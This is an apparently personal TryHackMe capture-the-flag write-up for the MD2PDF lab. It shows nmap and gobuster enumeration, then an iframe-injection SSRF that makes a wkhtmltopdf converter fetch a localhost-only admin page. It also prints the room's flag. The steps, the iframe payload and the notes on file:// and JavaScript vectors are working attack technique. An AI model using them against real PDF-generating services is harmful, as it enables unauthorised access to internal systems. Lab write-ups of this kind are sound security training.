---
tags:
  - CTF
  - TryHackMe
  - writeup
  - ssrf
  - html-injection
  - pdf-generator
  - iframe
  - web
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  flag: "flag{1f4a2b6ffeaf4707c43885d704eaee4b}"
---

# MD2PDF — TryHackMe

---

## Summary

A Markdown-to-PDF converter web app that accepts raw HTML in its input. Directory enumeration reveals an `/admin` endpoint returning 403 Forbidden with the message "This page can only be seen internally (localhost:5000)." The PDF renderer (wkhtmltopdf) processes HTML server-side, so injecting an `<iframe>` pointing to `http://localhost:5000/admin` causes the server to fetch its own admin page and embed the contents in the generated PDF. The downloaded PDF contains the flag. Classic SSRF via HTML injection in a server-side document renderer.

---

## Flags

| Flag | Value |
|------|-------|
| Flag | `flag{1f4a2b6ffeaf4707c43885d704eaee4b}` |

---

## Enumeration

```bash
echo "<TARGET_IP> md2pdf.thm" | sudo tee -a /etc/hosts
nmap -sC -sV <TARGET_IP>
```

```
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp   open  http    (Markdown-to-PDF converter)
5000/tcp open  http    (Internal service)
```

### Web Recon — Port 80

A simple interface with a text box for Markdown input and a "Convert to PDF" button. Standard Markdown works (`# Heading`, `**bold**`, etc.).

### Directory Enumeration

```bash
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/wordlists/dirb/common.txt
```

```
/admin    (Status: 403)
/convert  (Status: 405)
```

### Probing /admin

```bash
curl -v http://<TARGET_IP>/admin
```

```html
<h1>Forbidden</h1>
<p>This page can only be seen internally (localhost:5000)</p>
```

The admin page exists but is restricted to requests originating from `localhost:5000`. Direct access from our IP returns 403.

> [!note] **"localhost:5000" is the Key**
> The error message tells us exactly where to aim the SSRF. The internal service on port 5000 hosts the admin panel, and the restriction is IP-based (localhost only).

---

## Step 1 — Confirming HTML Injection in the PDF Renderer

The Markdown converter likely uses a tool like `wkhtmltopdf` that processes raw HTML. Test by submitting HTML directly:

```html
<h1>Test HTML Injection</h1>
```

Download the generated PDF. If the heading renders as styled HTML (not raw text), the renderer parses HTML tags. This confirms the injection vector.

---

## Step 2 — SSRF via iframe to Internal Admin Page

Craft an iframe that points to the internal admin service:

```html
<iframe src="http://localhost:5000/admin" width="1000" height="1000"></iframe>
```

Paste this into the Markdown input field and click "Convert to PDF."

The server-side renderer fetches `http://localhost:5000/admin` as part of generating the PDF. Since the request originates from the server itself (localhost), the 403 restriction is bypassed.

Download the generated PDF. The contents of the `/admin` page, including the flag, are embedded in the document:

```
flag{1f4a2b6ffeaf4707c43885d704eaee4b}
```

> [!tip] **Sizing the iframe**
> Use `width="1000" height="1000"` (or larger) to ensure the full admin page content is visible in the PDF. A default-sized iframe may clip the flag text.

---

## Attack Chain Summary

```
Port 80 Markdown-to-PDF converter → accepts raw HTML
  → Gobuster finds /admin → 403: "only accessible from localhost:5000"
  → Inject <iframe src="http://localhost:5000/admin"> into converter
  → Server-side renderer fetches localhost:5000/admin (SSRF)
  → Generated PDF contains admin page with flag
```

---

## Key Concepts

**Server-Side Request Forgery (SSRF)**

SSRF occurs when an attacker can make the server issue HTTP requests to internal or external targets on the attacker's behalf. In this room, the PDF renderer acts as a proxy: it fetches URLs embedded in HTML (iframes, images, stylesheets) from the server's perspective, meaning it has access to `localhost` and internal network resources. This bypasses IP-based access controls because the request originates from the server itself, not the attacker's machine. SSRF is OWASP A10:2021 (Server-Side Request Forgery).

**PDF Generator Vulnerabilities**

NahamSec famously said "99% of all PDF generators are vulnerable to something." Tools like wkhtmltopdf, Puppeteer, and headless Chrome that render HTML to PDF will follow links, resolve iframes, load images, and execute JavaScript as part of the rendering process. If user-supplied content feeds into these renderers without sanitization, the attacker gets SSRF (via iframes/images), LFI (via `file://` protocol), XSS (via JavaScript execution), and potentially RCE depending on the renderer's capabilities.

**IP-Based Access Controls are Bypassable**

Restricting access to `localhost` or `127.0.0.1` assumes no server-side component will proxy the request. Any feature that makes the server issue HTTP requests (PDF generators, webhook handlers, URL preview features, image fetchers) can be abused to bypass these restrictions. Proper mitigation requires application-level authentication, not just IP whitelisting.

---

## Lessons Learned

1. **PDF generators that accept HTML are high-value SSRF targets.** Any time you see a document converter (Markdown-to-PDF, HTML-to-PDF, URL-to-screenshot), test it with iframes, images, and link tags pointing to internal resources. The server will likely follow them.

2. **403 Forbidden with "localhost only" is an invitation for SSRF.** The error message itself provides the target URL. When a page is restricted to localhost access, look for any server-side feature that can proxy requests on your behalf.

3. **Always test raw HTML in Markdown parsers.** Many Markdown renderers pass through raw HTML tags without sanitization. This is by design in some Markdown specs (CommonMark allows inline HTML), which makes them inherently dangerous in server-side rendering contexts.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory enumeration (found /admin, /convert) |
| `curl` | Probing /admin for access control error message |
| Browser | Submitting HTML payload and downloading generated PDF |

---

*TryHackMe — MD2PDF | Pwned*
